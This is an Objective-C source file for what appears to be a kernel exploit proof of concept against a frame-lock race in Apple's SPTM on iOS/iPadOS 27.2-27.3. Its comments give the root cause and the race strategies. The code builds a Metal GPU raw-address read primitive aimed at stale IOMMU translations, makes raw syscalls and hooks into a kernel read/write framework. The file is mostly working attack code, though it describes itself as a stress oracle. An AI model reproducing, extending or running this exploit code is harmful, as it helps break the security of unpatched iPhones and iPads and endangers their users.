//
//  sptm_framelock_poc.m
//
//  v1.11 debug-page GPU-pin vs pwrite-retype frame-lock race PoC for the SPTM per-frame lock acquire-ordering bug live
//  on iOS/iPadOS 27.2-27.3 (SPTM 820.40.24 / 820.60.12) and fixed in 27.4
//  beta (SPTM 820.80.2).
//
//  Confirmed 27.4 fix (t8160, 6 sites):
//    * frame_acquire
//    * iommu_set_page_pinned_state
//    * SPTM_FUNCTIONID_MAP_TABLE (validate_tte)
//    * SPTM_FUNCTIONID_UNMAP_TABLE
//    * SPTM_FUNCTIONID_CONFIGURE_SHAREDREGION
//    * SPTM_FUNCTIONID_SET_SHARED_REGION
//  all change the per-FTE lock acquisition from `cash` (relaxed) to `casah`
//  (acquire). MAP_TABLE additionally reloads frame->type after the lock and
//  feeds the fresh type into the allowed-mapping transition bitmap check.
//
//  v1.11 compares detach/madvise/munmap strategies + phase timing
//  mprotect loops:
//    1. 32 MiB-aligned leaf page-table twigs: paired threads fault pages in
//       the same empty twig, then replace their pages with PROT_NONE so the
//       leaf table is freed and reallocated every cycle (map_table /
//       unmap_table / page-table retype contention).
//    2. Code-signed __TEXT page RX fault vs writable-private read fault,
//       driven concurrently on the same physical file frame
//       (XNU_USER_EXEC <-> XNU_DEFAULT retype + map_page/unmap_region).
//    3. GPU/IOMMU resource lifecycle churn: create IOSurface + texture, lock
//       and blit, submit without waiting, release while in flight; then
//       immediately fault/unmap a fresh twig page to reclaim freed frames as
//       page tables (iommu_set_page_pinned_state vs retype/free).
//    4. Shared file alias mprotect/mmap/munmap pattern-integrity workers.
//
//  When built inside the Terminus/Astral target (krw.h + darksword.h), v4
//  also adds read-only KRW telemetry: it walks this process's pmap with
//  Terminus's PAPT aperture table, verifies the root/leaf/data path against
//  a marker, and logs leaf page-table physical addresses while twig workers
//  churn them. It never writes page tables or SPTM metadata.
//
//  It is a race/stress oracle, not a reliable exploit. Run after Terminus
//  krw_init() succeeded (or as a standalone root binary on a vulnerable
//  build). Observe console/panic logs and anomaly counts.
//

#ifndef SPTM_FRAMELOCK_KEEP_TERMINUS
#define SPTM_FRAMELOCK_KEEP_TERMINUS 0
#endif
#ifndef SPTM_FRAMELOCK_HAVE_XPF
#define SPTM_FRAMELOCK_HAVE_XPF 1
#endif
#ifndef SPTM_FRAMELOCK_SKIP_PROBES
#define SPTM_FRAMELOCK_SKIP_PROBES 0
#endif
#ifndef SPTM_FRAMELOCK_SKIP_GPU_TESTS
#define SPTM_FRAMELOCK_SKIP_GPU_TESTS 0
#endif
/* v74: run Terminus diagnostics only; do not start the GPU unpin race. */
#ifndef SPTM_FRAMELOCK_PROBE_ONLY
#define SPTM_FRAMELOCK_PROBE_ONLY 0
#endif
#ifndef SPTM_FRAMELOCK_DEBUG_RACE
#define SPTM_FRAMELOCK_DEBUG_RACE 1
#endif
#ifndef SPTM_FRAMELOCK_DEBUG_SWEEP
#define SPTM_FRAMELOCK_DEBUG_SWEEP 0
#endif
#ifndef SPTM_FRAMELOCK_DEBUG_V53
#define SPTM_FRAMELOCK_DEBUG_V53 0
#endif
#ifndef SPTM_FRAMELOCK_DEBUG_DMAP
#define SPTM_FRAMELOCK_DEBUG_DMAP 0
#endif
#ifndef SPTM_FRAMELOCK_DMAP_TYPE_PROBE
#define SPTM_FRAMELOCK_DMAP_TYPE_PROBE 0
#endif
#ifndef SPTM_FRAMELOCK_DEBUG_FSWEEP
#define SPTM_FRAMELOCK_DEBUG_FSWEEP 0
#endif
#ifndef SPTM_FRAMELOCK_TPRO_PROBE
#define SPTM_FRAMELOCK_TPRO_PROBE 0
#endif

extern void fl_app_hold_main_thread(void) __attribute__((weak));
extern void fl_app_release_main_thread(void) __attribute__((weak));
#ifndef SPTM_FRAMELOCK_SKIP_RECYCLE_PROBES
#define SPTM_FRAMELOCK_SKIP_RECYCLE_PROBES 0
#endif
#ifndef SPTM_FRAMELOCK_LOCKWORD_PROBE
#define SPTM_FRAMELOCK_LOCKWORD_PROBE 0
#endif

#import "sptm_framelock_poc.h"
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#include <time.h>
@import IOSurface;
@import Metal;
#include <arpa/inet.h>
#include <compression.h>
#include <crt_externs.h>
#include <copyfile.h>
#include <dlfcn.h>
#include <sys/syscall.h>
#include <sys/clonefile.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <mach-o/dyld.h>
#include <mach-o/fat.h>
#include <mach/mach.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <pthread.h>
#include <setjmp.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#ifndef MAP_TPRO
#define MAP_TPRO 0x80000
#endif
#ifndef VM_FLAGS_TPRO
#define VM_FLAGS_TPRO 0x00001000
#endif
#include <mach/vm_statistics.h>
#include <mach/vm_inherit.h>
#include <mach/vm_prot.h>
#include <sys/sysctl.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <spawn.h>
extern char **environ;
#include <unistd.h>

#if defined(__has_include)
#  if __has_include("krw.h") && __has_include("krw_private.h")
#    define SPTM_FL_HAVE_TERMINUS 1
#import "krw.h"
#import "krw_private.h"
#  else
#    define SPTM_FL_HAVE_TERMINUS 0
#  endif
#else
#  define SPTM_FL_HAVE_TERMINUS 0
#endif

static bool fl_v40_krw_active(void);
static bool fl_v40_fte_raw(uint64_t pa, uint64_t *lo, uint64_t *hi);
static const char *fl_fte_type_name(uint8_t t);
static void fl_krw_probe_gpu_release_reuse(void);
static bool fl_krw_find_map_entry(uint64_t va, uint64_t *entryOut);
static void fl_fte_log_va(const char *tag, uint64_t va);
static void fl_krw_start(void);

#if SPTM_FL_HAVE_TERMINUS
extern kern_return_t mach_vm_protect(vm_map_t, mach_vm_address_t,
    mach_vm_size_t, boolean_t, vm_prot_t);
extern kern_return_t mach_vm_allocate(vm_map_t, mach_vm_address_t *,
    mach_vm_size_t, int);
extern kern_return_t mach_vm_map(vm_map_t, mach_vm_address_t *,
    mach_vm_size_t, mach_vm_offset_t, int, mach_port_t,
    mach_vm_offset_t, boolean_t, vm_prot_t, vm_prot_t, vm_inherit_t);
#if SPTM_FRAMELOCK_HAVE_XPF
extern int xpf_start_with_kernel_path(const char *kernelPath,
                                      const char *optSptmPath,
                                      const char *optTxmPath);
extern uint64_t xpf_item_resolve(const char *name);
extern const char *xpf_get_error(void);
extern void xpf_stop(void);
#endif
#endif


// ---------------------------------------------------------------------------
// Raw GPU-address probe harness (Metal 4 ArgumentTable + legacy compute prime)
// Used to convert the frame_acquire/retype collision into a stale-UAT/IOMMU
// translation primitive: prime a no-copy MTLBuffer over the debug pages, then
// release the buffer and retype the frame while probing the old GPU address.
// ---------------------------------------------------------------------------
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Wunguarded-availability-new"

static NSString *const kFLGMMUShaderSource = @"\n"
"#include <metal_stdlib>\n"
"using namespace metal;\n"
"kernel void copy_words(device const uint *src [[buffer(0)]],\n"
"                       device uint *dst [[buffer(1)]],\n"
"                       uint gid [[thread_position_in_grid]]) {\n"
"    dst[gid] = src[gid];\n"
"}\n"
"kernel void raw_probe(device const uint *src [[buffer(0)]],\n"
"                      device uint *dst [[buffer(1)]],\n"
"                      uint gid [[thread_position_in_grid]]) {\n"
"    dst[gid] = src[gid];\n"
"}\n";

@interface FLGMMUProbe : NSObject
@property (nonatomic, strong) id<MTLDevice> device;
@property (nonatomic, strong) id<MTLCommandQueue> legacyQueue;
@property (nonatomic, strong) id<MTLComputePipelineState> legacyPipeline;
@property (nonatomic, strong) id<MTL4CommandQueue> rawQueue;
@property (nonatomic, strong) id<MTL4CommandAllocator> allocator;
@property (nonatomic, strong) id<MTL4ArgumentTable> argTable;
@property (nonatomic, strong) id<MTLComputePipelineState> rawPipeline;
@property (nonatomic, strong) id<MTLBuffer> probeOut;
@property (nonatomic, strong) id<MTLBuffer> scratch;
@property (nonatomic, assign) uint32_t *probeOutPtr;
- (BOOL)setupWithDevice:(id<MTLDevice>)device
           scratchBytes:(NSUInteger)bytes
                  error:(NSError **)error;
- (BOOL)legacyCopyFrom:(id<MTLBuffer>)src words:(NSUInteger)words
                 error:(NSError **)error;
- (BOOL)legacyCopyWordsToBuffer:(id<MTLBuffer>)dst
                      fromBytes:(const void *)bytes
                      wordCount:(NSUInteger)words
                          error:(NSError **)error;
- (BOOL)rawReadAtAddress:(uint64_t)address
                   value:(uint32_t *)value
             errorString:(NSString **)errorString;
- (BOOL)rawReadAtAddress:(uint64_t)address
                   words:(uint32_t *)words
                   count:(NSUInteger)count
             errorString:(NSString **)errorString;
@end

@implementation FLGMMUProbe
- (BOOL)setupWithDevice:(id<MTLDevice>)device
           scratchBytes:(NSUInteger)bytes
                  error:(NSError **)error
{
    self.device = device;
    id<MTLLibrary> legacyLib = [device newLibraryWithSource:kFLGMMUShaderSource
                                                    options:nil error:error];
    if (!legacyLib) return NO;
    id<MTLFunction> legacyFn = [legacyLib newFunctionWithName:@"copy_words"];
    if (!legacyFn) return NO;
    self.legacyPipeline = [device newComputePipelineStateWithFunction:legacyFn
                                                                error:error];
    if (!self.legacyPipeline) return NO;
    self.legacyQueue = [device newCommandQueue];
    if (!self.legacyQueue) return NO;

    MTL4CompilerDescriptor *compilerDesc = [MTL4CompilerDescriptor new];
    id<MTL4Compiler> compiler = [device newCompilerWithDescriptor:compilerDesc
                                                             error:error];
    if (!compiler) return NO;
    MTL4LibraryDescriptor *libDesc = [MTL4LibraryDescriptor new];
    libDesc.source = kFLGMMUShaderSource;
    id<MTLLibrary> lib4 = [compiler newLibraryWithDescriptor:libDesc error:error];
    if (!lib4) return NO;
    MTL4LibraryFunctionDescriptor *fnDesc = [MTL4LibraryFunctionDescriptor new];
    fnDesc.name = @"raw_probe";
    fnDesc.library = lib4;
    MTL4ComputePipelineDescriptor *pipeDesc = [MTL4ComputePipelineDescriptor new];
    pipeDesc.computeFunctionDescriptor = fnDesc;
    pipeDesc.threadGroupSizeIsMultipleOfThreadExecutionWidth = YES;
    pipeDesc.maxTotalThreadsPerThreadgroup = 64;
    self.rawPipeline = [compiler newComputePipelineStateWithDescriptor:pipeDesc
                                                   compilerTaskOptions:nil
                                                                 error:error];
    if (!self.rawPipeline) return NO;
    self.rawQueue = [device newMTL4CommandQueue];
    if (!self.rawQueue) return NO;
    self.allocator = [device newCommandAllocator];
    if (!self.allocator) return NO;

    MTL4ArgumentTableDescriptor *atDesc = [MTL4ArgumentTableDescriptor new];
    atDesc.maxBufferBindCount = 2;
    atDesc.maxTextureBindCount = 0;
    atDesc.maxSamplerStateBindCount = 0;
    atDesc.initializeBindings = NO;
    atDesc.label = @"sptm-framelock-raw";
    self.argTable = [device newArgumentTableWithDescriptor:atDesc error:error];
    if (!self.argTable) return NO;

    self.probeOut = [device newBufferWithLength:256
                                        options:MTLResourceStorageModeShared];
    self.scratch = [device newBufferWithLength:bytes
                                       options:MTLResourceStorageModeShared];
    if (!self.probeOut || !self.scratch) return NO;
    self.probeOutPtr = (uint32_t *)self.probeOut.contents;
    memset(self.probeOutPtr, 0, 256);
    return YES;
}

- (BOOL)legacyCopyFrom:(id<MTLBuffer>)src words:(NSUInteger)words
                 error:(NSError **)error
{
    NSUInteger tg = 64;
    NSUInteger groups = (words + tg - 1) / tg;
    id<MTLCommandBuffer> cb = [self.legacyQueue commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
    if (!enc) return NO;
    [enc setComputePipelineState:self.legacyPipeline];
    [enc setBuffer:src offset:0 atIndex:0];
    [enc setBuffer:self.scratch offset:0 atIndex:1];
    [enc dispatchThreadgroups:MTLSizeMake(groups, 1, 1)
        threadsPerThreadgroup:MTLSizeMake(tg, 1, 1)];
    [enc endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    if (cb.status != MTLCommandBufferStatusCompleted) {
        if (error) *error = cb.error ?: [NSError errorWithDomain:@"FLGMMU" code:7
            userInfo:@{NSLocalizedDescriptionKey: @"legacy prime failed"}];
        return NO;
    }
    return YES;
}

- (BOOL)legacyCopyWordsToBuffer:(id<MTLBuffer>)dst
                      fromBytes:(const void *)bytes
                      wordCount:(NSUInteger)words
                          error:(NSError **)error
{
    if (words > 64) words = 64;
    if (!dst || !self.scratch || self.scratch.length < 256) {
        if (error) *error = [NSError errorWithDomain:@"FLGMMU" code:8
            userInfo:@{NSLocalizedDescriptionKey: @"legacy write invalid args"}];
        return NO;
    }
    memset(self.scratch.contents, 0, 256);
    if (bytes && words) memcpy(self.scratch.contents, bytes, words * sizeof(uint32_t));
    id<MTLCommandBuffer> cb = [self.legacyQueue commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
    if (!enc) return NO;
    [enc setComputePipelineState:self.legacyPipeline];
    [enc setBuffer:self.scratch offset:0 atIndex:0];
    [enc setBuffer:dst offset:0 atIndex:1];
    [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1)
        threadsPerThreadgroup:MTLSizeMake(64, 1, 1)];
    [enc endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    if (cb.status != MTLCommandBufferStatusCompleted) {
        if (error) *error = cb.error ?: [NSError errorWithDomain:@"FLGMMU" code:9
            userInfo:@{NSLocalizedDescriptionKey: @"legacy write failed"}];
        return NO;
    }
    return YES;
}

- (BOOL)rawReadAtAddress:(uint64_t)address
                   words:(uint32_t *)words
                   count:(NSUInteger)count
             errorString:(NSString **)errorString
{
    if (count > 32) count = 32;
    if (!words) count = 0;
    @try {
        [self.argTable setAddress:(MTLGPUAddress)address atIndex:0];
        [self.argTable setAddress:(MTLGPUAddress)self.probeOut.gpuAddress atIndex:1];
    } @catch (NSException *ex) {
        if (errorString) *errorString = [NSString stringWithFormat:@"setAddress threw: %@", ex];
        return NO;
    }
    memset(self.probeOutPtr, 0, 256);
    id<MTL4CommandBuffer> cb = [self.device newCommandBuffer];
    if (!cb) {
        if (errorString) *errorString = @"newCommandBuffer returned nil";
        return NO;
    }
    [cb beginCommandBufferWithAllocator:self.allocator];
    id<MTL4ComputeCommandEncoder> enc = [cb computeCommandEncoder];
    if (!enc) {
        [cb endCommandBuffer];
        if (errorString) *errorString = @"computeCommandEncoder nil";
        return NO;
    }
    [enc setComputePipelineState:self.rawPipeline];
    [enc setArgumentTable:self.argTable];
    [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1)
        threadsPerThreadgroup:MTLSizeMake(32, 1, 1)];
    [enc endEncoding];
    [cb endCommandBuffer];

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    MTL4CommitOptions *opts = [MTL4CommitOptions new];
    __block NSError *commitError = nil;
    [opts addFeedbackHandler:^(id<MTL4CommitFeedback> feedback) {
        commitError = feedback.error;
        dispatch_semaphore_signal(sem);
    }];
    id<MTL4CommandBuffer> buffers[1] = { cb };
    [self.rawQueue commit:buffers count:1 options:opts];
    if (dispatch_semaphore_wait(sem,
            dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC)) != 0) {
        [self.allocator reset];
        if (errorString) *errorString = @"MTL4 commit timeout";
        return NO;
    }
    [self.allocator reset];
    if (commitError) {
        if (errorString) *errorString = commitError.localizedDescription;
        return NO;
    }
    if (count && words) memcpy(words, self.probeOutPtr, count * sizeof(uint32_t));
    return YES;
}

- (BOOL)rawReadAtAddress:(uint64_t)address
                   value:(uint32_t *)value
             errorString:(NSString **)errorString
{
    uint32_t w = 0;
    if (![self rawReadAtAddress:address words:&w count:1 errorString:errorString])
        return NO;
    if (value) *value = w;
    return YES;
}
@end
#pragma clang diagnostic pop

static sptm_fl_log_cb gFL_Logger = NULL;
static _Atomic int gFL_Stop = 0;
static _Atomic int gFL_ParkAfterReentry = 0;
static _Atomic int gFL_ParkedThreads = 0;
static int gFL_RawMsgFd = -1;
static _Atomic uint64_t gFL_ReclaimPte = 0;
static _Atomic int gFL_GPUUseDebugRW = 0;

static inline long fl_raw_syscall3(long num, long a0, long a1, long a2)
{
    register long x0 __asm__("x0") = a0;
    register long x1 __asm__("x1") = a1;
    register long x2 __asm__("x2") = a2;
    register long x16 __asm__("x16") = num;
    unsigned long carry = 0;
    __asm__ volatile("svc #0x80\n\tcset %0, cs"
                     : "=r"(carry), "+r"(x0), "+r"(x1), "+r"(x2)
                     : "r"(x16)
                     : "memory", "cc");
    return carry ? -x0 : x0;
}

static void fl_raw_str(const char *s)
{
    if (gFL_RawMsgFd < 0 || !s) return;
    long n = 0;
    while (s[n]) n++;
    if (n > 0)
        (void)fl_raw_syscall3(4, (long)gFL_RawMsgFd, (long)s, n);
}

static void fl_raw_kv(const char *key, uint64_t v)
{
    char b[96];
    long p = 0;
    while (key[p] && p < 40) { b[p] = key[p]; p++; }
    b[p++] = '0'; b[p++] = 'x';
    for (int shift = 60; shift >= 0; shift -= 4) {
        int nyb = (int)((v >> shift) & 0xf);
        b[p++] = (char)(nyb < 10 ? ('0' + nyb) : ('a' + nyb - 10));
    }
    b[p++] = '\n';
    if (gFL_RawMsgFd >= 0)
        (void)fl_raw_syscall3(4, (long)gFL_RawMsgFd, (long)b, p);
}

#define FL_RAW_MSG(msg) fl_raw_str(msg)

static void fl_raw_sync(void)
{
    if (gFL_RawMsgFd >= 0)
        (void)fl_raw_syscall3(95, (long)gFL_RawMsgFd, 0, 0);
}
static _Atomic unsigned long gFL_Anomalies = 0;
static _Atomic unsigned long gFL_CanaryIters = 0;
static _Atomic unsigned long gFL_CanaryBad = 0;
static _Atomic unsigned long gFL_CanaryFaultHits = 0;
static _Atomic unsigned long gFL_RecycleIters = 0;
static _Atomic unsigned long gFL_RecycleAnonToLeaf = 0;
static _Atomic unsigned long gFL_RecycleAnonToData = 0;
static _Atomic unsigned long gFL_RecycleLeafToAnon = 0;
static _Atomic unsigned long gFL_RecycleHitsLogged = 0;
static _Atomic unsigned long gFL_GpuRelRound = 0;
static _Atomic unsigned long gFL_GpuRelPrimeOk = 0;
static _Atomic unsigned long gFL_GpuRelPrimeFail = 0;
static _Atomic unsigned long gFL_GpuRelLeafReuse = 0;
static _Atomic unsigned long gFL_GpuRelDataReuse = 0;
static _Atomic unsigned long gFL_GpuRelDeallocs = 0;
static _Atomic unsigned long gFL_GpuRelWaitUs = 0;
static _Atomic unsigned long gFL_GpuRelStillHeld = 0;
static _Atomic unsigned long gFL_V64Attempts = 0;
static _Atomic unsigned long gFL_V64Probes = 0;
static _Atomic unsigned long gFL_V64Magic = 0;
static _Atomic unsigned long gFL_V64Zero = 0;
static _Atomic unsigned long gFL_V64Other = 0;
static _Atomic unsigned long gFL_V64Deallocs = 0;
static _Atomic unsigned long gFL_V65Guard = 0;
static _Atomic unsigned long gFL_V66ReplaceOk = 0;
static _Atomic unsigned long gFL_V66ReplaceFail = 0;
static _Atomic unsigned long gFL_V66DetachOk = 0;
static _Atomic unsigned long gFL_Iters[4];

static uint8_t *gPTBase = NULL;
static size_t gPTSpan = 0;
static size_t gPageSize = 0;
static size_t gTwigSpan = 0;
static off_t gFL_SignedFileOff = -1;
static int gFL_SignedFileFd = -1;
static _Atomic uintptr_t gFL_FileRxVa[2];
static _Atomic uintptr_t gFL_FileRwVa[2];
static _Atomic unsigned long gFL_FileGen[2];
static _Atomic int gFL_FileStable[2];
static char gFL_ExePath[PATH_MAX];
static _Atomic int gFL_SignedFileReady = 0;
static id<MTLDevice> gMTLDevice = nil;
static unsigned long gFL_PteChecks = 0;
static unsigned long gFL_PteValid = 0;
static _Atomic int gFL_FileMapErrLogged = 0;
static uint8_t *gFL_GPUArena = NULL;
static _Atomic int gFL_GPUSlotBusy[16];
static _Atomic int gFL_GPUReclaimLock[2];
static _Atomic unsigned long gFL_NoCopyIters = 0;
static _Atomic unsigned long gFL_NoCopyReclaims = 0;
static _Atomic int gFL_NoCopyErrLogged = 0;
static _Atomic unsigned long gFL_ReuseChecks = 0;
static _Atomic unsigned long gFL_ReuseValid = 0;
static _Atomic unsigned long gFL_ReuseL3Hits = 0;
static _Atomic unsigned long gFL_ReuseDataHits = 0;
static _Atomic unsigned long gFL_ReuseMissSlot = 0;
static _Atomic unsigned long gFL_ReuseMissTwig = 0;
static _Atomic unsigned long gFL_ReuseHitLogs = 0;
static _Atomic unsigned long gFL_FileGpuIters = 0;
static _Atomic int gFL_FileGpuErrLogged = 0;
static uint8_t *gFL_DebugMap = NULL;
static uint8_t *gFL_DebugRWMap = NULL;
static uint8_t *gFL_DebugPlainMap = NULL;
static uint8_t *gFL_DebugBuf = NULL;
static size_t gFL_DebugSize = 0;
static int gFL_DebugFd = -1;
static char gFL_DebugPath[PATH_MAX];
static _Atomic int gFL_DebugReady = 0;
static _Atomic unsigned long gFL_DebugFaultIters = 0;
static _Atomic unsigned long gFL_DebugSignalHits = 0;
static _Atomic unsigned long gFL_DebugPwriteIters = 0;
/*
 * Signal handlers must not touch lazy thread-local storage: __tlv_bootstrap
 * may allocate the TLS block through dyld/malloc, which is not safe from a
 * signal handler and recursively faults.  Track the active recovery jump
 * buffer in a lock-free table keyed by the raw arm64 thread pointer.
 */
#define FL_DEBUG_JMP_SLOTS 512
static _Atomic(uintptr_t) gFL_DebugJmpOwner[FL_DEBUG_JMP_SLOTS];
static _Atomic(uintptr_t) gFL_DebugJmpBuf[FL_DEBUG_JMP_SLOTS];

static inline uintptr_t fl_debug_thread_key(void)
{
    uintptr_t tp;
    __asm__ volatile("mrs %0, tpidr_el0" : "=r"(tp));
    return tp;
}

static inline int fl_debug_jmp_find(uintptr_t key, int claim)
{
    for (int i = 0; i < FL_DEBUG_JMP_SLOTS; i++) {
        uintptr_t owner = atomic_load_explicit(
            &gFL_DebugJmpOwner[i], memory_order_acquire);
        if (owner == key) return i;
        if (owner == 0 && claim) {
            uintptr_t expected = 0;
            if (atomic_compare_exchange_strong_explicit(
                    &gFL_DebugJmpOwner[i], &expected, key,
                    memory_order_acq_rel, memory_order_acquire))
                return i;
            if (expected == key) return i;
        }
    }
    return -1;
}

static inline void fl_set_debug_jmp(sigjmp_buf *jb)
{
    uintptr_t key = fl_debug_thread_key();
    int slot = fl_debug_jmp_find(key, jb != NULL);
    if (slot >= 0) {
        atomic_store_explicit(&gFL_DebugJmpBuf[slot],
                              (uintptr_t)jb, memory_order_release);
    }
}

static inline sigjmp_buf *fl_get_debug_jmp(void)
{
    uintptr_t key = fl_debug_thread_key();
    int slot = fl_debug_jmp_find(key, 0);
    if (slot < 0) return NULL;
    return (sigjmp_buf *)atomic_load_explicit(&gFL_DebugJmpBuf[slot],
                                              memory_order_acquire);
}
static _Atomic unsigned long gFL_DebugGpuIters = 0;
static _Atomic int gFL_DebugGpuErrLogged = 0;
static _Atomic int gFL_DebugPhase = 0; // 0=fault,2=gpu prime,3=gpu release,1=pwrite retype,4=raw probe
static _Atomic unsigned long gFL_DebugPhaseCycles = 0;
static FLGMMUProbe *gFLGMMU = nil;
static _Atomic uint64_t gFL_DebugRawVA = 0;
static _Atomic uint32_t gFL_DebugMagic = 0;
static _Atomic int gFL_GpuPrimed = 0;
static _Atomic int gFL_GpuReleased = 0;
static _Atomic unsigned long gFL_RawProbes = 0;
static _Atomic unsigned long gFL_RawMagic = 0;
static _Atomic unsigned long gFL_RawZero = 0;
static _Atomic unsigned long gFL_RawOther = 0;
static _Atomic unsigned long gFL_RawStale = 0;
static _Atomic unsigned long gFL_GpuDeallocs = 0;
static _Atomic int gFL_RawErrLogged = 0;
static _Atomic int gFL_Phase4FteLogged = 0;

// v1.11 debug-page GPU-pin vs pwrite-retype race telemetry
static _Atomic unsigned long gFL_DbgRetypeIters = 0;
static _Atomic unsigned long gFL_DbgPwriteOk = 0;
static _Atomic unsigned long gFL_DbgRefaultOk = 0;
static _Atomic unsigned long gFL_DbgSigbus = 0;
static _Atomic unsigned long gFL_DbgGpuIters = 0;
static _Atomic unsigned long gFL_DbgGpuWritesOk = 0;
static _Atomic unsigned long gFL_DbgGpuChanged = 0;
static _Atomic unsigned long gFL_DbgGpuRestored = 0;
static _Atomic int gFL_DbgGpuChangedLogged = 0;
static _Atomic int gFL_DbgGpuStart = 0;
static _Atomic int gFL_DbgGpuBusy = 0;
static _Atomic int gFL_DbgGpuAck = 0;
static _Atomic unsigned long gFL_DbgCurAttempt = 0;
static _Atomic unsigned long gFL_DbgRefaultedId = 0;
static _Atomic unsigned long gFL_DbgRefaultDuringGpu = 0;
static _Atomic unsigned long gFL_DbgPrimeOk = 0;
static _Atomic unsigned long gFL_DbgPrimeFail = 0;
static _Atomic unsigned long gFL_DbgWinChanged = 0;
static _Atomic unsigned long gFL_DbgRefaultPhase = 0;
static _Atomic int gFL_LastSigcode = 0;
static _Atomic uintptr_t gFL_LastSigaddr = 0;
static _Atomic int gFL_DbgSigbusLogged = 0;
static _Atomic int gFL_LastSignum = 0;
static _Atomic int gFL_DbgGpuReady = 0;
static _Atomic int gFL_DbgGo = 0;
static _Atomic int gFL_DbgDelayUs = 0;
static _Atomic long long gFL_DbgDelayNs = 0;
static _Atomic int gFL_DbgPageIdx = 0;
static _Atomic int gFL_PostRetypeGo = 0;
static _Atomic int gFL_PostRetypeGpuDone = 0;
static _Atomic int gFL_PostRetypePage = 0;
static _Atomic unsigned long gFL_PostRetypeIters = 0;
static _Atomic unsigned long gFL_PostRetypeRefaultOk = 0;
static _Atomic unsigned long gFL_PostRetypeSigbus = 0;
static _Atomic unsigned long gFL_PostRetypePrimeOk = 0;
static _Atomic unsigned long gFL_PostRetypePrimeFail = 0;
static _Atomic unsigned long gFL_PostRetypeWritesOk = 0;
static _Atomic unsigned long gFL_PostRetypeChanged = 0;
static _Atomic unsigned long gFL_PostRetypeRestored = 0;
static _Atomic int gFL_PostRetypeErrLogged = 0;
static _Atomic int gFL_AsyncPage = 0;
static _Atomic int gFL_AsyncPageSlot[4];
static _Atomic int gFL_AsyncPubSeq[2];
static _Atomic int gFL_AsyncPinnedSeq[2];
static _Atomic unsigned long gFL_AsyncGpuDeallocs[2];
static _Atomic unsigned long gFL_AsyncCpuIters = 0;
static _Atomic unsigned long gFL_AsyncPwriteOk = 0;
static _Atomic unsigned long gFL_AsyncRefaultOk = 0;
static _Atomic unsigned long gFL_AsyncSigbus = 0;
static _Atomic unsigned long gFL_AsyncUnpinRetries = 0;
static _Atomic unsigned long gFL_AsyncUnpinMaxUs = 0;
static _Atomic unsigned long gFL_AsyncUnpinTimeouts = 0;
static _Atomic unsigned long gFL_AsyncGpuIters = 0;
static _Atomic unsigned long gFL_AsyncPrimeOk = 0;
static _Atomic unsigned long gFL_AsyncPrimeFail = 0;
static _Atomic unsigned long gFL_AsyncWritesOk = 0;
static _Atomic unsigned long gFL_AsyncChanged = 0;
static _Atomic unsigned long gFL_AsyncRestored = 0;
static _Atomic unsigned long gFL_AsyncReadWriteMarker = 0;
static _Atomic unsigned long gFL_AsyncReadWriteOrig = 0;
static _Atomic unsigned long gFL_AsyncReadWriteOther = 0;
static _Atomic unsigned long gFL_AsyncReadRestoreOrig = 0;
static _Atomic unsigned long gFL_AsyncReadRestoreMarker = 0;
static _Atomic unsigned long gFL_AsyncReadRestoreOther = 0;
static _Atomic int gFL_AsyncOtherLogs = 0;
static _Atomic unsigned long gFL_AsyncOtherPageWrite[256];
static _Atomic unsigned long gFL_AsyncOtherPageRestore[256];
static _Atomic int gFL_AsyncErrLogged = 0;
static _Atomic int gFL_SweepGo = 0;
static _Atomic int gFL_SweepGpuWait = 0;
static _Atomic int gFL_SweepGpuDone = 0;
static _Atomic int gFL_SweepRefaultDone = 0;
static _Atomic int gFL_SweepRefaultOkId = 0;
static _Atomic int gFL_SweepPage = 0;
static _Atomic long long gFL_SweepDelayNs = 0;
static _Atomic unsigned long gFL_SweepIters = 0;
static _Atomic unsigned long gFL_SweepPrimeOk = 0;
static _Atomic unsigned long gFL_SweepPrimeFail = 0;
static _Atomic unsigned long gFL_SweepRefaultOk = 0;
static _Atomic unsigned long gFL_SweepSigbus = 0;
static _Atomic unsigned long gFL_SweepStaleCand = 0;
static _Atomic int gFL_SweepLogCount = 0;
static _Atomic unsigned long gFL_V53PwriteOk = 0;
static _Atomic unsigned long gFL_V53RefaultOk = 0;
static _Atomic unsigned long gFL_V53Sigbus = 0;
static _Atomic unsigned long gFL_V53GpuIters = 0;
static _Atomic unsigned long gFL_V53PrimeOk = 0;
static _Atomic unsigned long gFL_V53PrimeFail = 0;
static _Atomic unsigned long gFL_V53Changed = 0;
static _Atomic unsigned long gFL_V53Restored = 0;
static _Atomic int gFL_V53ErrLogged = 0;
static _Atomic int gFL_DmapGo = 0;
static _Atomic int gFL_DmapGpuWait = 0;
static _Atomic int gFL_DmapGpuDone = 0;
static _Atomic int gFL_DmapPwriteDone = 0;
static _Atomic int gFL_DmapPwriteOkId = 0;
static _Atomic int gFL_DmapPage = 0;
static _Atomic long long gFL_DmapDelayNs = 0;
static _Atomic unsigned long gFL_DmapIters = 0;
static _Atomic unsigned long gFL_DmapFaultOk = 0;
static _Atomic unsigned long gFL_DmapFaultSigbus = 0;
static _Atomic unsigned long gFL_DmapPwriteOk = 0;
static _Atomic unsigned long gFL_DmapPrimeOk = 0;
static _Atomic unsigned long gFL_DmapPrimeFail = 0;
static _Atomic unsigned long gFL_DmapStaleCand = 0;
static _Atomic int gFL_DmapLogCount = 0;
static _Atomic int gFL_DmapErrLogged = 0;
static _Atomic int gFL_FsGo = 0;
static _Atomic int gFL_FsGpuWait = 0;
static _Atomic int gFL_FsGpuDone = 0;
static _Atomic int gFL_FsFaultDone = 0;
static _Atomic int gFL_FsFaultOkId = 0;
static _Atomic int gFL_FsPage = 0;
static _Atomic int gFL_FsPageReady = 0;
static _Atomic int gFL_FsPwriteDone = 0;
